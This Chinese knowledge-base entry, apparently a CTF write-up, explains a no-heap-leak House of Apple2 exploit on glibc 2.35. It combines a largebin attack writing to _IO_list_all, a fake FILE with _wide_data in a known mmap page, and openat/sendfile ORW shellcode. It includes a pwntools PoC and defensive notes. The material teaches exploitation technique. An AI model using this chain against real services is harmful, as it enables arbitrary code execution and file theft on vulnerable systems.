---
id: binary-pwn-heap-house-of-apple2-known-mmap-wide-data-no-heap-leak
title: 无 heap 泄露的 House of Apple2：largebin attack 把 fake FILE 块地址写进 _IO_list_all，_wide_data 放已知 mmap 区域
type: scenario
domain: binary
path: binary/pwn/heap
technique: apple2-known-mmap-wide-data-largebin-no-heap-leak
tags:
- pwn
- heap
- glibc235
- house-of-apple2
- fsop
- largebin-attack
- io-list-all
- mmap
- wide-data
- orw
- seccomp
- ctf
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1143
  verified_at: '2026-12-13T10:10:53+08:00'
  notes: 已对照原文 futureheap 源码截图与完整 exp 核对；修正 mmap 大小为 0x1000，补齐 drop 顺序与 PoC 的 _lock 字段；largebin 同 bin 尺寸与 _wide_data 偏移已核，原题未复跑
url: /docs/binary/pwn/heap/binary-pwn-heap-house-of-apple2-known-mmap-wide-data-no-heap-leak/
draft: false
kb_aliases:
- 无 heap 泄露 House of Apple2
- _wide_data 放已知 mmap
- largebin attack _IO_list_all
- fake FILE 地址自动写入
- openat sendfile ORW
- futureheap
---

## 一句话结论

在 glibc 2.35 堆题中拿不到 heap 基址、只能泄露 libc 与一块固定 mmap 地址时，仍可走 House of Apple2：用 largebin attack 把即将插入的 victim 块（即承载 fake `_IO_FILE` 的堆块）地址自动写进 `_IO_list_all`——攻击者不需要知道这个堆地址；fake FILE 中需要绝对地址的 `_wide_data`（以及 `_lock`）字段指向已知 mmap 区域，把 `_IO_wide_data` 与 ORW shellcode 都布置在那里，触发 FSOP 即可执行。

## 原理

- **两处需要绝对地址、一处不需要**：FSOP 链需要 fake `_IO_FILE`、`_wide_data` 和 vtable。vtable 用 libc 中的 `_IO_wfile_jumps`（libc 已泄露）；`_wide_data` 指针必须指向可写可读的已知地址（本题用泄露的固定 mmap 区）；而 fake FILE 自身的堆地址不需要已知——largebin attack 的写原语恰好是"把 victim 块地址写到目标"。
- **largebin attack 自写 victim 地址**：把已在 largebin 中的块 A 的 `bk_nextsize` 改成 `_IO_list_all - 0x20`，再让一个更小的块 B 插入同一 largebin（B 的地址即 fake FILE 所在块）。插入路径执行 `bck->fd_nextsize = victim` 时，把 B 的地址写到 `bk_nextsize + 0x20 = _IO_list_all`。攻击者随后对 B 做 UAF 编辑，写入 fake `_IO_FILE` 结构，内容完全可控。
- **fake FILE 关键字段**：`_flags` 等字段满足 FSOP 触发条件（如 `_mode`/`_wide_data`/`_lock` 布局），`_wide_data = mmap_addr + 0x200`，`vtable = _IO_wfile_jumps`；`_wide_data` 结构内 `+0x68`、`+0xe0` 等字段再指向 mmap 内的已知地址，保证 `_IO_wfile_overflow`/`seekoff` 路径能走到 `_IO_wdoallocbuf` 等可控指针。
- **mmap 区域同时放 shellcode**：程序把一块固定地址 `mmap(0,0x1000,7,...)` 暴露给用户写（本题通过可逆的自定义 base64 检查后 `read` 写入），于是 `[mmap, mmap+0x200)` 放 ORW shellcode、`mmap+0x200` 起放 `_IO_wide_data`，FSOP 最终跳到该页执行。
- **地址泄露**：初始化用 `srand(seed)` 生成 rand 值并与 `&setvbuf`、mmap 地址异或后打印；`seed` 又被 16 字节名字拷贝覆盖成攻击者可控值，因此本地复现 rand 序列即可把 libc 与 mmap 地址异或回来（已知种子的 glibc rand 预测）。
- **seccomp 黑名单**：本题禁 `write/open/socket/execve/execveat`，因此最终 shellcode 用 `openat` + `sendfile(1, fd, NULL, len)` 两条调用把 flag 直接送到 stdout。
- **edit 次数受限**：`fix` 只给 3 次，所以每次编辑都要承担多个作用：一次设 `bk_nextsize`，一次写 fake FILE，其余用程序自身的 mmap 写入通道完成。

## 触发条件

- glibc 2.35 等存在 `_IO_wfile_jumps`/House of Apple2 路径、且 `_IO_list_all` 可被 largebin attack 改写的版本。
- 有 UAF（free 不清指针）与可控的 largebin `bk_nextsize`；申请大小能覆盖 largebin 范围。
- 能泄露 libc 与至少一块固定可写 mmap 地址；无法泄露 heap 亦可。
- 存在把用户数据写入固定 mmap 的通道（作为 shellcode/`_wide_data` 落点）。
- seccomp 至少放行 `openat`、`sendfile`（或等价读写调用）。

## 利用步骤

1. 先泄露 libc 与 mmap：控制 `srand` 的种子（名字拷贝覆盖），本地用同一 libc 复现 `rand()`，把打印的异或值还原。
2. 布置两个 largebin 候选块（如 0x530 与 0x520 落入同一 largebin index）：`build(0,0x520)` 后 `drop(0)` 进 unsorted，再申请 0x530 让块 0 排入 largebin；`build(1,0x510)` 后 `drop(1)` 留在 unsorted。
3. `fix(0, p64(0)*3 + p64(_IO_list_all - 0x20))` 改写 largebin 块 0 的 `bk_nextsize`。
4. 申请同尺寸块触发插入：较小的块 1 被排序进 largebin，`bck->fd_nextsize = victim` 把块 1 的地址写入 `_IO_list_all`。
5. 对块 1 做 UAF 编辑写入 fake `_IO_FILE`：`_wide_data=mmap+0x200`、`vtable=_IO_wfile_jumps`，其余字段满足触发条件。
6. 通过程序的 mmap 写入通道提交 `orw_shellcode.ljust(0x200,'\x90') + wide_data`，让 shellcode 与 `_IO_wide_data` 各就各位。
7. 触发 IO/退出路径（如退出时 flush `_IO_list_all`），FSOP 进入 mmap 页执行 `openat`+`sendfile` 读 flag。

## PoC

```python
# 菜单：build(idx,size) / fix(idx,content)（限 3 次）/ drop(idx) / 选项 4 经换表 base64 检查后写 mmap
leak = known_seed_rand_leak()       # srand(可控种子) 复现 rand，XOR 还原
libc.address = leak.libc
fortune = leak.mmap                 # 固定 mmap 基址

build(0, 0x520)                     # 块 0，chunk 0x530
build(4, 0x600); build(1, 0x510)    # 0x600 分隔块 + 块 1（fake FILE 所在块，chunk 0x520）
build(5, 0x600)
drop(0)                             # 块 0 进 unsorted
build(2, 0x530)                     # 排序块 0 进 largebin
drop(1)                             # 块 1 留在 unsorted
fix(0, p64(0) * 3 + p64(libc.sym["_IO_list_all"] - 0x20))  # largebin attack 写点

build(3, 0x530)                     # 触发插入，把块 1 地址写进 _IO_list_all

fake = p64(0) * 2 + p64(1) + p64(2)                        # 满足 FSOP 的字段
fake = fake.ljust(0x78, b"\x00") + p64(fortune + 0x4a0)    # _lock -> mmap 内零区（FAKE FILE+0x88）
fake = fake.ljust(0x90, b"\x00") + p64(fortune + 0x200)    # _wide_data -> 已知 mmap
fake = fake.ljust(0xc8, b"\x00") + p64(libc.sym["_IO_wfile_jumps"])
fix(1, fake)                        # 对 _IO_list_all 指向的块写 fake FILE

wide = b"\x00" * 0x68 + p64(fortune) + b"\x00" * (0xe0 - 0x70) + p64(fortune + 0x200)
io.sendline(b"4")
io.sendline(base64_table_encode_required_input())          # 过自定义换表检查
io.send(asm(shellcraft.openat(0, "/flag\x00")) +
        asm(shellcraft.sendfile(1, 3, 0, 0x100)).ljust(0x200, b"\x90") + wide)
# 触发 IO/退出后进入 mmap 页执行
```

说明：字段偏移（`_wide_data` +0x90、vtable +0xc8、`_IO_wide_data` +0x68/+0xe0）、申请尺寸与数组下标均按目标 libc/二进制调整；本机未复跑原题，结构照原文 exp 与截图核对。

## 变体与关联

- 变体：能泄露 heap 时可直接在堆上布置 fake FILE 与 `_wide_data`，见 [[binary-pwn-heap-edit-oob-freed-largebin-house-of-apple2-orw]]、[[binary-pwn-heap-aes-key-known-then-largebin-io-list-all-house-of-apple2-orw]]。
- 变体：largebin attack 写 `_IO_list_all`/`stderr` 的其他终点见 [[binary-pwn-heap-largebin-io-list-all-wide-file-setcontext-orw]]、[[binary-pwn-heap-glibc235-offby-null-unlink-bss-size-array-largebin-apple2-stderr]]。
- 关联：[[crypto-prng-glibc-rand-output-sequence-prediction]]（已知种子复现 glibc rand）、[[binary-pwn-sandbox-escape-orw-missing-read-sendfile-preadv-mmap]]（sendfile 读文件）、[[binary-pwn-sandbox-escape-orw-missing-open-openat-retfq-i386-open]]（openat 替代 open）。
- 边界：glibc 新版 vtable 校验、`_IO_wfile_jumps` 移除或 `_IO_list_all` 触发路径变化会使链失效；没有固定可写 mmap 时 `_wide_data` 需另找已知地址。

## 检测与防御

- 升级 glibc 并开启 vtable 校验；避免把 `_IO_list_all` 等 FSOP 关键指针暴露给可被 largebin attack 改写的路径。
- 不提供固定地址 RWX mmap 与"用户可写任意数据到已知地址"的通道；seccomp 应按能力白名单（禁 openat/sendfile 组合），而不是只黑名单少数调用。
- 堆实现侧：free 后清指针、edit 检查大小与下标；对 largebin `bk_nextsize` 异常值做校验。
